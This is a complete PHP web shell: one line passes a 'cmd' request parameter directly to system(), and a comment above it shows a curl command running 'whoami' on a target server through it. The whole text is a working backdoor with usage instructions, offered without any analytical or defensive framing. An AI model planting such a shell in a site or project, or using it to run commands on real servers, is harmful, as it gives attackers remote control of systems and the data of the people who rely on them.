//  curl <TARGET> --get --data-urlencode 'cmd=whoami'
<?php if(isset($_GET["cmd"])) system($_GET["cmd"]); ?>
